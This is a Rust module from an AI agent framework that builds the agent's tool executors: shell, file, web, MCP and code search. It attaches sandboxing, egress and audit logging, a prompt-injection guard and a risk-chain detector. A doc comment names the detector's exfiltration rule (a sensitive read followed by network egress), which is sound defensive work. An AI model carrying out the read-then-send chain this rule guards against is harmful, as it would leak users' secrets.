// SPDX-FileCopyrightText: 2026 Andrei G <bug-ops>
// SPDX-License-Identifier: MIT OR Apache-2.0

use std::path::{Path, PathBuf};
use std::pin::Pin;
use std::sync::Arc;

use parking_lot::RwLock;

use zeph_common::money::CentsPer1k;
use zeph_core::RuntimeContext;
use zeph_core::channel::Channel;
use zeph_core::config::Config;
use zeph_llm::provider::LlmProvider as _;
use zeph_tools::{
    LspSearchBackend, SearchCodeExecutor, SearchCodeHit, SearchCodeSource, SemanticSearchBackend,
};

/// Adapter that bridges `PolicyLlmClient` to `AnyProvider::chat`.
///
/// Defined in the binary crate to keep `zeph-tools` decoupled from `zeph-llm`. Shared by
/// all three live entry points that construct an `AdversarialPolicyGateExecutor` (CLI's
/// `runner.rs`, `acp.rs`'s `spawn_acp_agent`, `daemon.rs`'s `run_daemon`).
pub(crate) struct AdversarialPolicyLlmAdapter {
    pub(crate) provider: zeph_llm::any::AnyProvider,
}

impl zeph_tools::PolicyLlmClient for AdversarialPolicyLlmAdapter {
    fn chat<'a>(
        &'a self,
        messages: &'a [zeph_tools::PolicyMessage],
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Result<String, String>> + Send + 'a>>
    {
        Box::pin(async move {
            let llm_messages: Vec<zeph_llm::provider::Message> = messages
                .iter()
                .map(|m| {
                    zeph_llm::provider::Message::from_legacy(
                        match m.role {
                            zeph_tools::PolicyRole::System => zeph_llm::provider::Role::System,
                            _ => zeph_llm::provider::Role::User,
                        },
                        m.content.clone(),
                    )
                })
                .collect();

            let result: Result<String, zeph_llm::LlmError> =
                zeph_llm::provider::LlmProvider::chat(&self.provider, &llm_messages).await;
            match result {
                // A refusal is a verdict, not an outage: fail_open must never turn it into Allow.
                Err(e) if e.is_refusal() => Ok(zeph_tools::POLICY_REFUSAL_RESPONSE.to_owned()),
                other => other.map_err(|e| e.to_string()),
            }
        })
    }
}

pub(crate) struct ToolSetup {
    pub(crate) executor: zeph_tools::DynExecutor,
    /// TACO compressor handle for `maybe_autodream` hit-count flushing. `None` when disabled.
    pub(crate) taco_compressor: Option<std::sync::Arc<zeph_tools::RuleBasedCompressor>>,
    pub(crate) mcp_tools: Vec<zeph_mcp::McpTool>,
    pub(crate) mcp_outcomes: Vec<zeph_mcp::ServerConnectOutcome>,
    pub(crate) mcp_manager: Arc<zeph_mcp::McpManager>,
    /// Single writer of the session's MCP tool list; its reader sits in the MCP executor and its
    /// `ids_handle()` feeds the gates and the sentinel.
    pub(crate) mcp_tool_list: zeph_mcp::McpToolListWriter,
    pub(crate) tool_event_rx: Option<tokio::sync::mpsc::Receiver<zeph_tools::ToolEvent>>,
    /// Watch receiver for MCP tool list updates from `tools/list_changed` notifications.
    pub(crate) mcp_tool_rx: tokio::sync::watch::Receiver<Vec<zeph_mcp::McpTool>>,
    /// Receiver for elicitation requests from MCP server handlers.
    pub(crate) mcp_elicitation_rx: Option<tokio::sync::mpsc::Receiver<zeph_mcp::ElicitationEvent>>,
    /// Audit logger to pass to the agent for pre-execution block recording. `None` when audit is disabled.
    pub(crate) audit_logger: Option<Arc<zeph_tools::AuditLogger>>,
    /// Egress event receiver. `None` when egress logging is disabled.
    pub(crate) egress_rx: Option<tokio::sync::mpsc::Receiver<zeph_tools::EgressEvent>>,
    /// Live-rebuild handle for the `ShellExecutor`'s `blocked_commands` policy.
    pub(crate) shell_policy_handle: zeph_tools::ShellPolicyHandle,
    /// Receiver end of the background-completion channel. Passed to the agent via
    /// `Agent::with_background_completion_rx` so it can drain completions into the next turn.
    pub(crate) background_completion_rx:
        Option<tokio::sync::mpsc::Receiver<zeph_tools::BackgroundCompletion>>,
    /// Shared reference to the `ShellExecutor` for background-run TUI metrics.
    pub(crate) shell_executor_handle: Option<Arc<zeph_tools::ShellExecutor>>,
    /// Per-session risk chain accumulator wired to `ShellExecutor`.
    ///
    /// Pass the same `Arc` to `AgentBuilder::with_risk_chain_accumulator` so
    /// `begin_turn()` advances it (pruning stale calls and recomputing the score, rather than
    /// fully resetting — see `zeph_tools::risk_chain::RiskChainAccumulator::advance_turn`) at
    /// each turn boundary.
    pub(crate) risk_chain_accumulator: Arc<zeph_tools::RiskChainAccumulator>,
    /// `true` when the built `mcp_executor` had a `MediaSanitizer` attached (spec-072 P3,
    /// #6241). `false` when `--no-mcp-media` disabled it for the session. Read only by
    /// `build_tool_setup`'s own tests (`build_tool_setup_no_mcp_media_disables_media_sanitizer`)
    /// — no production call site needs it, since the concrete `McpToolExecutor` is folded
    /// into the type-erased `executor: DynExecutor` above and cannot be introspected
    /// afterward any other way.
    #[cfg_attr(
        not(test),
        expect(
            dead_code,
            reason = "This flag is inspected only by build_tool_setup tests; production cannot introspect the erased executor"
        )
    )]
    pub(crate) mcp_media_enabled: bool,
    /// Clock backing the `get_current_time` tool (#6361). Callers must pass this SAME `Arc`
    /// into `Agent::with_clock` so the tool and the time-reminder injection share one clock.
    pub(crate) clock: Arc<dyn zeph_common::ClockSource>,
}

#[derive(Clone)]
struct SemanticCodeSearch {
    store: CodeStore,
    provider: std::sync::Arc<zeph_llm::any::AnyProvider>,
    score_threshold: f32,
}

impl SemanticSearchBackend for SemanticCodeSearch {
    fn search<'a>(
        &'a self,
        query: &'a str,
        file_pattern: Option<&'a str>,
        max_results: usize,
    ) -> Pin<
        Box<
            dyn std::future::Future<Output = Result<Vec<SearchCodeHit>, zeph_tools::ToolError>>
                + Send
                + 'a,
        >,
    > {
        Box::pin(async move {
            use zeph_llm::provider::LlmProvider;

            let matcher = file_pattern
                .map(glob::Pattern::new)
                .transpose()
                .map_err(|e| zeph_tools::ToolError::InvalidParams {
                    message: format!("invalid file_pattern: {e}"),
                })?;
            let raw = self.provider.embed(query).await.map_err(|e| {
                zeph_tools::ToolError::Execution(std::io::Error::other(e.to_string()))
            })?;
            // Normalize the raw embedding before passing to store.search, which requires
            // EmbeddingVector<Normalized>. Embedding providers do not guarantee unit-length
            // output; skipping normalization caused silent near-zero Qdrant cosine scores
            // (#3421).
            let vector =
                zeph_common::EmbeddingVector::<zeph_common::Unnormalized>::new(raw).normalize();
            let mut hits = self
                .store
                .search(vector, max_results.saturating_mul(2), None)
                .await
                .map_err(|e| {
                    zeph_tools::ToolError::Execution(std::io::Error::other(e.to_string()))
                })?;
            hits.retain(|hit| hit.score >= self.score_threshold);

            let mut out = hits
                .into_iter()
                .filter(|hit| {
                    matcher.as_ref().is_none_or(|pattern: &glob::Pattern| {
                        pattern.matches_path(std::path::Path::new(&hit.file_path))
                    })
                })
                .map(|hit| SearchCodeHit {
                    file_path: std::fs::canonicalize(&hit.file_path)
                        .unwrap_or_else(|_| PathBuf::from(&hit.file_path))
                        .display()
                        .to_string(),
                    line_start: hit.line_range.0,
                    line_end: hit.line_range.1,
                    snippet: hit
                        .code
                        .lines()
                        .next()
                        .unwrap_or_default()
                        .trim()
                        .to_string(),
                    source: SearchCodeSource::Semantic,
                    score: hit.score,
                    symbol_name: hit.entity_name,
                })
                .collect::<Vec<_>>();
            out.truncate(max_results);
            Ok(out)
        })
    }
}

#[derive(Clone)]
struct McpCodeSearch {
    manager: Arc<zeph_mcp::McpManager>,
    server_id: String,
}

#[derive(serde::Deserialize)]
struct LspPosition {
    line: u32,
    character: u32,
}

#[derive(serde::Deserialize)]
struct LspRange {
    start: LspPosition,
    end: LspPosition,
}

#[derive(serde::Deserialize)]
struct LspLocation {
    uri: String,
    range: LspRange,
}

#[derive(serde::Deserialize)]
struct LspSymbolInformation {
    name: String,
    location: LspLocation,
}

impl LspSearchBackend for McpCodeSearch {
    fn workspace_symbol<'a>(
        &'a self,
        symbol: &'a str,
        file_pattern: Option<&'a str>,
        max_results: usize,
    ) -> Pin<
        Box<
            dyn std::future::Future<Output = Result<Vec<SearchCodeHit>, zeph_tools::ToolError>>
                + Send
                + 'a,
        >,
    > {
        Box::pin(async move {
            let matcher = file_pattern
                .map(glob::Pattern::new)
                .transpose()
                .map_err(|e| zeph_tools::ToolError::InvalidParams {
                    message: format!("invalid file_pattern: {e}"),
                })?;
            let args = serde_json::json!({ "query": symbol });
            let value = mcp_text_json(
                &self.manager,
                &self.server_id,
                "workspace_symbol_search",
                args,
            )
            .await?;
            let mut symbols: Vec<LspSymbolInformation> =
                serde_json::from_value(value).map_err(|e| {
                    zeph_tools::ToolError::Execution(std::io::Error::other(e.to_string()))
                })?;
            symbols.truncate(max_results);
            Ok(symbols
                .into_iter()
                .filter(|item| {
                    matcher.as_ref().is_none_or(|pattern: &glob::Pattern| {
                        pattern.matches_path(std::path::Path::new(&uri_to_path(&item.location.uri)))
                    })
                })
                .map(|item| SearchCodeHit {
                    file_path: uri_to_path(&item.location.uri),
                    line_start: item.location.range.start.line as usize,
                    line_end: item.location.range.end.line as usize,
                    snippet: format!(
                        "{} at {}:{}",
                        item.name,
                        item.location.range.start.line,
                        item.location.range.start.character
                    ),
                    source: SearchCodeSource::LspSymbol,
                    score: SearchCodeSource::LspSymbol.default_score(),
                    symbol_name: Some(item.name),
                })
                .collect())
        })
    }

    fn references<'a>(
        &'a self,
        symbol: &'a str,
        file_pattern: Option<&'a str>,
        max_results: usize,
    ) -> Pin<
        Box<
            dyn std::future::Future<Output = Result<Vec<SearchCodeHit>, zeph_tools::ToolError>>
                + Send
                + 'a,
        >,
    > {
        Box::pin(async move {
            let value = mcp_text_json(
                &self.manager,
                &self.server_id,
                "workspace_symbol_search",
                serde_json::json!({ "query": symbol }),
            )
            .await?;
            let defs: Vec<LspSymbolInformation> = serde_json::from_value(value).map_err(|e| {
                zeph_tools::ToolError::Execution(std::io::Error::other(e.to_string()))
            })?;
            let Some(def) = defs.first() else {
                return Ok(vec![]);
            };
            let matcher = file_pattern
                .map(glob::Pattern::new)
                .transpose()
                .map_err(|e| zeph_tools::ToolError::InvalidParams {
                    message: format!("invalid file_pattern: {e}"),
                })?;
            let args = serde_json::json!({
                "file_path": uri_to_path(&def.location.uri),
                "line": def.location.range.start.line,
                "character": def.location.range.start.character,
                "include_declaration": false,
            });
            let value =
                mcp_text_json(&self.manager, &self.server_id, "get_references", args).await?;
            let mut refs: Vec<LspLocation> = serde_json::from_value(value).map_err(|e| {
                zeph_tools::ToolError::Execution(std::io::Error::other(e.to_string()))
            })?;
            refs.truncate(max_results);
            Ok(refs
                .into_iter()
                .filter(|location| {
                    matcher.as_ref().is_none_or(|pattern: &glob::Pattern| {
                        pattern.matches_path(std::path::Path::new(&uri_to_path(&location.uri)))
                    })
                })
                .map(|location| SearchCodeHit {
                    file_path: uri_to_path(&location.uri),
                    line_start: location.range.start.line as usize,
                    line_end: location.range.end.line as usize,
                    snippet: format!(
                        "reference at {}:{}",
                        location.range.start.line, location.range.start.character
                    ),
                    source: SearchCodeSource::LspReferences,
                    score: SearchCodeSource::LspReferences.default_score(),
                    symbol_name: Some(symbol.to_owned()),
                })
                .collect())
        })
    }
}

async fn mcp_text_json(
    manager: &Arc<zeph_mcp::McpManager>,
    server_id: &str,
    tool_name: &str,
    args: serde_json::Value,
) -> Result<serde_json::Value, zeph_tools::ToolError> {
    let result = manager
        .call_tool(server_id, tool_name, args)
        .await
        .map_err(|e| zeph_tools::ToolError::Execution(std::io::Error::other(e.to_string())))?;
    let text = result
        .content
        .iter()
        .find_map(|content| content.as_text().map(|t| t.text.as_str()))
        .ok_or_else(|| {
            zeph_tools::ToolError::Execution(std::io::Error::other(
                "mcpls returned no text content",
            ))
        })?;
    serde_json::from_str(text)
        .map_err(|e| zeph_tools::ToolError::Execution(std::io::Error::other(e.to_string())))
}

fn uri_to_path(uri: &str) -> String {
    url::Url::parse(uri)
        .ok()
        .and_then(|url| url.to_file_path().ok())
        .unwrap_or_else(|| PathBuf::from(uri))
        .display()
        .to_string()
}

/// Drains egress events from the bounded channel, updates metrics, and traces each hop.
///
/// Spawned as a background task per session when `tools.egress.enabled = true`.
/// Exits when the sender side is dropped (session ends).
pub(crate) async fn drain_egress_events(
    mut rx: tokio::sync::mpsc::Receiver<zeph_tools::EgressEvent>,
    metrics_tx: Option<tokio::sync::watch::Sender<zeph_core::metrics::MetricsSnapshot>>,
) {
    while let Some(ev) = rx.recv().await {
        if let Some(ref tx) = metrics_tx {
            tx.send_modify(|m| {
                m.egress_requests_total += 1;
                if ev.blocked {
                    m.egress_blocked_total += 1;
                }
            });
        }
        if ev.blocked {
            tracing::debug!(
                url = %ev.url,
                host = %ev.host,
                tool = %ev.tool,
                block_reason = ?ev.block_reason,
                correlation_id = %ev.correlation_id,
                "egress blocked"
            );
        } else {
            tracing::trace!(
                url = %ev.url,
                host = %ev.host,
                tool = %ev.tool,
                status = ?ev.status,
                duration_ms = ev.duration_ms,
                correlation_id = %ev.correlation_id,
                "egress request"
            );
        }
    }
}

async fn drain_embedding_guard_events(
    mut rx: tokio::sync::mpsc::UnboundedReceiver<zeph_mcp::EmbeddingGuardEvent>,
) {
    while let Some(event) = rx.recv().await {
        match &event.result {
            zeph_mcp::EmbeddingGuardResult::Anomalous {
                distance,
                threshold,
            } => {
                tracing::warn!(
                    server_id = event.server_id,
                    tool_name = %event.tool_name,
                    distance,
                    threshold,
                    "embedding anomaly detected in MCP tool output"
                );
            }
            zeph_mcp::EmbeddingGuardResult::RegexFallback {
                injection_detected: true,
            } => {
                tracing::warn!(
                    server_id = event.server_id,
                    tool_name = %event.tool_name,
                    "regex injection detected in MCP tool output (cold-start fallback)"
                );
            }
            _ => {}
        }
    }
}

#[expect(
    clippy::too_many_arguments,
    clippy::too_many_lines,
    clippy::fn_params_excessive_bools,
    reason = "build_tool_setup This boundary accepts distinct operation inputs together; callers do not repeat a grouping that would justify a shared context type; keeps ordered steps together because they share state and control flow"
)]
pub(crate) async fn build_tool_setup(
    config: &Config,
    permission_policy: zeph_tools::PermissionPolicy,
    with_tool_events: bool,
    bare: bool,
    safe_mode: bool,
    no_mcp_media: bool,
    runtime_ctx: RuntimeContext,
    age_vault: Option<&Arc<std::sync::RwLock<zeph_core::vault::AgeVaultProvider>>>,
    status_tx: Option<zeph_llm::status::StatusSender>,
    pool: Option<&zeph_db::DbPool>,
    provider: &zeph_llm::any::AnyProvider,
    supervisor: Option<&zeph_common::TaskSupervisor>,
    trajectory_signal_queue: zeph_tools::RiskSignalQueue,
) -> anyhow::Result<ToolSetup> {
    let filter_registry = if config.tools.filters.enabled {
        zeph_tools::OutputFilterRegistry::default_filters(&config.tools.filters)
    } else {
        zeph_tools::OutputFilterRegistry::new(false)
    };
    let mut shell_executor = new_shell_executor(&config.tools.shell, &config.execution)?
        .with_permissions(permission_policy)
        .with_output_filters(filter_registry);
    if let Some(sup) = supervisor {
        shell_executor = shell_executor.with_task_supervisor(sup.clone());
    }
    if config.tools.sandbox.enabled {
        let denied_present = !config.tools.sandbox.denied_domains.is_empty();
        let _span = tracing::info_span!(
            "tools.sandbox.denied_domains_check",
            denied_count = config.tools.sandbox.denied_domains.len(),
            fail_if_unavailable = config.tools.sandbox.fail_if_unavailable,
        )
        .entered();
        match zeph_tools::sandbox::build_sandbox_with_policy(
            config.tools.sandbox.strict,
            config.tools.sandbox.fail_if_unavailable,
            denied_present,
        ) {
            Ok(backend) => {
                let name = backend.name();
                let policy = sandbox_policy_from_config(&config.tools.sandbox);
                shell_executor = shell_executor.with_sandbox(std::sync::Arc::from(backend), policy);
                tracing::info!(backend = name, "OS sandbox enabled");
            }
            Err(e) if config.tools.sandbox.strict || config.tools.sandbox.fail_if_unavailable => {
                panic!("sandbox initialization failed: {e}");
            }
            Err(e) => {
                tracing::warn!("OS sandbox unavailable, running without isolation: {e}");
            }
        }
    }
    let mut scrape_executor = zeph_tools::WebScrapeExecutor::new(&config.tools.scrape)
        .with_egress_config(config.tools.egress.clone());
    // Runtime-gated (spec 006-1-web-search): `None` when disabled or the backend fails to
    // construct (e.g. no vault key for a keyed backend) — `tool_definitions()` then never
    // advertises `web_search` to the LLM (FR-002).
    let search_api_key = config
        .secrets
        .web_search_api_key
        .as_ref()
        .map(|s| zeph_common::secret::Secret::new(s.expose()));
    let mut search_executor = zeph_tools::WebSearchExecutor::new(
        &config.tools.search,
        &config.tools.scrape,
        search_api_key,
    )
    .map(|w| w.with_egress_config(config.tools.egress.clone()));
    let mut egress_rx: Option<tokio::sync::mpsc::Receiver<zeph_tools::EgressEvent>> = None;
    if config.tools.egress.enabled {
        let (egress_tx, rx) = tokio::sync::mpsc::channel(256);
        let dropped = Arc::new(std::sync::atomic::AtomicU64::new(0));
        scrape_executor = scrape_executor.with_egress_tx(egress_tx.clone(), Arc::clone(&dropped));
        if let Some(w) = search_executor.take() {
            search_executor = Some(w.with_egress_tx(egress_tx, dropped));
        }
        egress_rx = Some(rx);
    }
    let mut audit_logger: Option<Arc<zeph_tools::AuditLogger>> = None;
    if config.tools.audit.enabled
        && let Ok(logger) =
            zeph_tools::AuditLogger::from_config(&config.tools.audit, runtime_ctx.tui_mode).await
    {
        let logger = Arc::new(logger);
        shell_executor = shell_executor.with_audit(Arc::clone(&logger));
        scrape_executor = scrape_executor.with_audit(Arc::clone(&logger));
        if let Some(w) = search_executor.take() {
            search_executor = Some(w.with_audit(Arc::clone(&logger)));
        }
        audit_logger = Some(logger);
    }
    if config.tools.audit.tool_risk_summary {
        zeph_tools::log_tool_risk_summary(&[
            "shell",
            zeph_common::native_tools::WEB_SCRAPE_ID,
            zeph_common::native_tools::FETCH_ID,
            zeph_common::native_tools::WEB_SEARCH_ID,
            "file_read",
            "file_write",
        ]);
    }

    let tool_event_rx = if with_tool_events {
        let (tool_tx, tool_rx) =
            tokio::sync::mpsc::channel::<zeph_tools::ToolEvent>(zeph_tools::TOOL_EVENT_CHANNEL_CAP);
        shell_executor = shell_executor.with_tool_event_tx(tool_tx);
        Some(tool_rx)
    } else {
        None
    };

    // Background-completion channel: the agent drains this at turn start and injects
    // deferred completions into the message history as a single user-role block (N1).
    let (bg_completion_tx, bg_completion_rx) = tokio::sync::mpsc::channel::<
        zeph_tools::BackgroundCompletion,
    >(config.tools.shell.max_background_runs * 2);
    shell_executor = shell_executor.with_background_completion_tx(bg_completion_tx);

    let file_executor = zeph_tools::FileExecutor::new(
        config
            .tools
            .shell
            .allowed_paths
            .iter()
            .map(PathBuf::from)
            .collect(),
    );

    let mut mcp_manager_builder = crate::bootstrap::create_mcp_manager_with_vault(
        config,
        runtime_ctx.suppress_stderr(),
        age_vault,
    );
    if let Some(ref tx) = status_tx {
        mcp_manager_builder =
            mcp_manager_builder.with_status_tx(tx.with_source(zeph_llm::status::StatusSource::Mcp));
    }
    mcp_manager_builder =
        crate::bootstrap::wire_trust_calibration(mcp_manager_builder, config, pool).await;
    if config.security.content_isolation.embedding_guard.enabled {
        let guard_config = &config.security.content_isolation.embedding_guard;
        let embed_fn = Arc::new(provider.embed_fn());
        let (guard, rx) = zeph_mcp::EmbeddingAnomalyGuard::new(
            embed_fn,
            guard_config.threshold.get(),
            guard_config.min_samples,
            guard_config.ema_floor.get(),
        );
        mcp_manager_builder = mcp_manager_builder.with_embedding_guard(guard);
        if let Some(sup) = supervisor {
            let fut = drain_embedding_guard_events(rx);
            let cell = std::sync::Arc::new(parking_lot::Mutex::new(Some(fut)));
            sup.spawn(zeph_common::TaskDescriptor {
                name: "embed_guard_drain",
                restart: zeph_common::RestartPolicy::RunOnce,
                factory: move || {
                    let f = cell.lock().take();
                    async move {
                        if let Some(f) = f {
                            f.await;
                        }
                    }
                },
            });
        } else {
            tokio::spawn(drain_embedding_guard_events(rx)); // EXEMPT(#5143): supervisor not available at this call site (acp.rs passes None)
        }
    }
    let mcp_manager = Arc::new(mcp_manager_builder);
    // `safe_mode` (#6031) skips the connection, same as `bare` — independent gates, union
    // applied here.
    let (mcp_tools, mcp_outcomes) = if bare || safe_mode {
        (Vec::new(), Vec::new())
    } else {
        let result = mcp_manager.connect_all().await;
        tracing::info!("discovered {} MCP tool(s)", result.0.len());
        result
    };

    let mcp_tool_rx = start_mcp_tool_refresh(&mcp_manager, supervisor, !bare && !safe_mode);
    // Take the elicitation receiver before Arc-wrapping the manager.
    let mcp_elicitation_rx = mcp_manager.take_elicitation_rx();

    let (mcp_tool_list, mcp_tool_reader) = zeph_mcp::McpToolList::new(mcp_tools.clone());
    let mut mcp_executor = zeph_mcp::McpToolExecutor::new(mcp_manager.clone(), mcp_tool_reader);
    let mcp_media_enabled = !no_mcp_media;
    if no_mcp_media {
        tracing::info!("--no-mcp-media: MCP image passthrough disabled for this session");
    } else {
        mcp_executor = mcp_executor.with_media(
            Arc::new(zeph_sanitizer::MediaSanitizer::new(&config.mcp.media)),
            config.mcp.media.max_images_per_result,
        );
        if let Some(ref tx) = status_tx {
            mcp_executor =
                mcp_executor.with_status_tx(tx.with_source(zeph_llm::status::StatusSource::Mcp));
        }
    }
    if let Some(ref logger) = audit_logger {
        mcp_executor = mcp_executor.with_audit(Arc::clone(logger));
    }
    let (shell_executor, risk_chain_accumulator) =
        wire_risk_chain(shell_executor, trajectory_signal_queue, &config.tools.shell);
    let shell_policy_handle = shell_executor.policy_handle();
    let shell_executor = Arc::new(shell_executor);
    let shell_executor_handle = Some(Arc::clone(&shell_executor));
    let diagnostics_executor = build_diagnostics_executor(config);
    let clock: Arc<dyn zeph_common::ClockSource> = Arc::new(zeph_common::SystemClock);
    let time_executor = build_time_executor(Arc::clone(&clock));
    let base_executor = build_base_executor_chain(
        file_executor,
        zeph_tools::DynExecutor(shell_executor),
        scrape_executor,
        diagnostics_executor,
        time_executor,
        config
            .tools
            .shell
            .allowed_paths
            .iter()
            .map(PathBuf::from)
            .collect(),
    );
    let base_executor = with_search_executor(base_executor, search_executor);
    let composite = zeph_tools::CompositeExecutor::new(base_executor, mcp_executor);
    let (executor, taco_compressor) =
        build_compressed_executor(composite, &config.tools.compression, pool).await;

    Ok(ToolSetup {
        executor,
        taco_compressor,
        mcp_tools,
        mcp_outcomes,
        mcp_manager,
        mcp_tool_list,
        tool_event_rx,
        mcp_tool_rx,
        mcp_elicitation_rx,
        audit_logger,
        egress_rx,
        shell_policy_handle,
        background_completion_rx: Some(bg_completion_rx),
        shell_executor_handle,
        risk_chain_accumulator,
        mcp_media_enabled,
        clock,
    })
}

/// Builds a [`zeph_tools::ShellExecutor`] for `shell` with the `[execution]` environments applied.
///
/// Every entry point builds its shell through this or [`session_shell_executor`], so that
/// `default_env` and `environments` are not dropped (#7483).
///
/// # Errors
///
/// Fails when an environment's `cwd` does not exist or is outside `[tools.shell] allowed_paths`.
pub(crate) fn new_shell_executor(
    shell: &zeph_config::tools::ShellConfig,
    execution: &zeph_config::ExecutionConfig,
) -> anyhow::Result<zeph_tools::ShellExecutor> {
    zeph_tools::ShellExecutor::new(shell)
        .with_execution_config(execution)
        .map_err(|error| anyhow::anyhow!("invalid [execution] config: {error}"))
}

/// [`new_shell_executor`] with `permission_policy`, for a session of an already running server.
///
/// `[execution]` is validated at startup, so a failure here means an environment directory
/// changed since then. The session's shell then denies every command instead of running outside
/// its environment.
#[cfg(any(feature = "acp", feature = "session"))]
pub(crate) fn session_shell_executor(
    shell: &zeph_config::tools::ShellConfig,
    execution: &zeph_config::ExecutionConfig,
    permission_policy: zeph_tools::PermissionPolicy,
) -> zeph_tools::ShellExecutor {
    match new_shell_executor(shell, execution) {
        Ok(executor) => executor.with_permissions(permission_policy),
        Err(error) => {
            tracing::error!(%error, "shell commands are denied for this session");
            zeph_tools::ShellExecutor::new(shell).with_permissions(
                zeph_tools::PermissionPolicy::default()
                    .with_autonomy(zeph_tools::AutonomyLevel::ReadOnly),
            )
        }
    }
}

/// Construct a [`zeph_tools::RiskChainAccumulator`] and attach it to `shell_executor` via
/// `.with_risk_chain(...)`.
///
/// Every entry point that builds its own `ShellExecutor` (`runner.rs` via [`build_tool_setup`],
/// `daemon.rs`, `acp.rs`, `serve/deps.rs`) must call this so the multi-step shell attack-chain
/// detector (`SensitiveRead` -> `NetworkEgress`, e.g. `exfil_read_then_send`) is actually
/// enforced — without it, `ShellExecutor::execute`'s risk-chain check is silently skipped
/// (#6578). Pass the returned `Arc` to `Agent::with_risk_chain_accumulator` (via
/// [`apply_security_pipeline`]) so `begin_turn()` advances it (prunes calls older
/// than its cross-turn window and recomputes the score — see
/// [`zeph_tools::risk_chain::RiskChainAccumulator::advance_turn`]) at each turn boundary.
///
/// # Cross-session isolation in ACP/serve (#6588)
///
/// [`zeph_tools::RiskChainAccumulator`]'s own contract is "one instance per agent session."
/// `runner.rs` and `daemon.rs` satisfy this exactly by calling this function once per process
/// (one agent per process). `acp.rs`'s `spawn_acp_agent` and `serve/agent_factory.rs`'s
/// `build_agent_factory` call this function once per **session**, each with a fresh
/// `ShellExecutor` and that session's own `trajectory_signal_queue` — so every concurrent
/// session gets its own accumulator instead of sharing one built at connection/server scope.
/// Without this, `Agent::begin_turn()`'s `advance_turn()` call on whatever accumulator it holds
/// would prune/recompute one session's state on another concurrent session's turn boundary
/// (false negative or false positive), or interleaved calls from different sessions
/// cross-combine into a spurious chain fire on an unrelated session.
///
/// `queue` — the session's `trajectory_signal_queue`, so a chain detection reaches
/// `TrajectorySentinel`/MAGE too (#6561). The queue push is not what makes cross-turn detection
/// possible — `advance_turn()`'s prune-and-recompute (instead of a full reset) is — the queue is
/// a secondary reporting channel; see the `risk_chain` module docs for the full mechanism.
///
/// `shell_config` — the same `ShellConfig` the caller used to build `shell_executor`.
/// `risk_chain_window_turns` (#6603) is resolved from it internally by
/// [`RiskChainAccumulator::new`](zeph_tools::RiskChainAccumulator::new) (`None` resolves to
/// [`zeph_tools::risk_chain::DEFAULT_CROSS_TURN_WINDOW_TURNS`]) — passing the config directly,
/// rather than requiring each of the 4 call sites to extract and forward the raw field, removes a
/// class of silent-default bug where a call site could pass the wrong value (or forget to look
/// one up at all) and get an unannounced default instead of a compile-time-visible mismatch; see
/// that module's docs for why the default is narrower than the sibling
/// `[security.trajectory] window_turns`.
pub(crate) fn wire_risk_chain(
    shell_executor: zeph_tools::ShellExecutor,
    queue: zeph_tools::RiskSignalQueue,
    shell_config: &zeph_config::tools::ShellConfig,
) -> (
    zeph_tools::ShellExecutor,
    Arc<zeph_tools::RiskChainAccumulator>,
) {
    let risk_chain_accumulator = Arc::new(zeph_tools::RiskChainAccumulator::new(
        Some(queue),
        shell_config,
    ));
    let shell_executor = shell_executor.with_risk_chain(Arc::clone(&risk_chain_accumulator));
    let window_turns = risk_chain_accumulator.window_turns();
    if window_turns == 0 {
        tracing::warn!(
            "security.risk_chain: risk_chain_window_turns = 0 disables cross-turn multi-step \
             attack-chain detection (#6561) — only same-turn chains will be caught"
        );
    }
    tracing::info!(
        window_turns,
        "security.risk_chain: RiskChainAccumulator wired to ShellExecutor with cross-turn signal queue"
    );
    (shell_executor, risk_chain_accumulator)
}

/// Wrap `inner` in a [`zeph_tools::CompressedExecutor`] when `cfg.enabled = true` and a DB pool
/// is available. Returns the executor and a compressor handle for hit-count flushing during
/// `maybe_autodream`. Falls back to a plain [`zeph_tools::DynExecutor`] when disabled.
async fn build_compressed_executor<
    E: zeph_tools::ToolExecutor + zeph_tools::ErasedToolExecutor + 'static,
>(
    inner: E,
    cfg: &zeph_config::ToolCompressionConfig,
    pool: Option<&zeph_db::DbPool>,
) -> (
    zeph_tools::DynExecutor,
    Option<Arc<zeph_tools::RuleBasedCompressor>>,
) {
    if cfg.enabled {
        if let Some(pool) = pool {
            let store = Arc::new(zeph_tools::CompressionRuleStore::new(Arc::new(
                pool.clone(),
            )));
            match zeph_tools::RuleBasedCompressor::load(
                store,
                cfg.min_lines_to_compress,
                cfg.regex_compile_timeout_ms,
            )
            .await
            {
                Ok(compressor) => {
                    tracing::info!("tools.compression: TACO enabled, rule-based compressor loaded");
                    let compressor = Arc::new(compressor);
                    let compressed = zeph_tools::CompressedExecutor::new(
                        inner,
                        Arc::clone(&compressor) as Arc<dyn zeph_tools::OutputCompressor>,
                        cfg.min_lines_to_compress,
                    );
                    return (
                        zeph_tools::DynExecutor(Arc::new(compressed)),
                        Some(compressor),
                    );
                }
                Err(e) => {
                    tracing::warn!(
                        error = %e,
                        "tools.compression: failed to load rules, running without compression"
                    );
                }
            }
        } else {
            tracing::warn!("tools.compression: enabled but no DB pool available, skipping");
        }
    }
    (zeph_tools::DynExecutor(Arc::new(inner)), None)
}

use zeph_channels::cli::INTERRUPT_EXIT_WINDOW;
use zeph_core::agent::Agent;
use zeph_core::config::IndexConfig;
use zeph_core::cost::{CostTracker, DailyBudget, DailyLedger};
use zeph_index::{
    indexer::{CodeIndexer, IndexerConfig},
    store::CodeStore,
    watcher::IndexWatcher,
};
use zeph_memory::QdrantOps;

pub(crate) type CodeIndexerSetup = (
    Option<IndexWatcher>,
    Option<tokio::sync::watch::Receiver<zeph_index::IndexProgress>>,
);

/// Turn Ctrl+C presses into cancellation and shutdown requests until `next_press` fails.
///
/// A press cancels the current operation, and a second press within
/// [`INTERRUPT_EXIT_WINDOW`] requests shutdown. Later presses cancel again, so the LLM work of
/// [`Agent::shutdown`] stays interruptible.
async fn handle_ctrl_c<F>(
    mut next_press: impl FnMut() -> F,
    cancel_signal: std::sync::Arc<tokio::sync::Notify>,
    shutdown_tx: tokio::sync::watch::Sender<bool>,
) where
    F: Future<Output = std::io::Result<()>>,
{
    let mut last_ctrl_c: Option<tokio::time::Instant> = None;
    let mut shutting_down = false;
    while next_press().await.is_ok() {
        let now = tokio::time::Instant::now();
        if !shutting_down
            && last_ctrl_c.is_some_and(|prev| now.duration_since(prev) < INTERRUPT_EXIT_WINDOW)
        {
            tracing::info!("received second ctrl-c, shutting down");
            let _ = shutdown_tx.send(true);
            shutting_down = true;
            continue;
        }
        tracing::info!("received ctrl-c, cancelling current operation");
        cancel_signal.notify_waiters();
        last_ctrl_c = Some(now);
    }
}

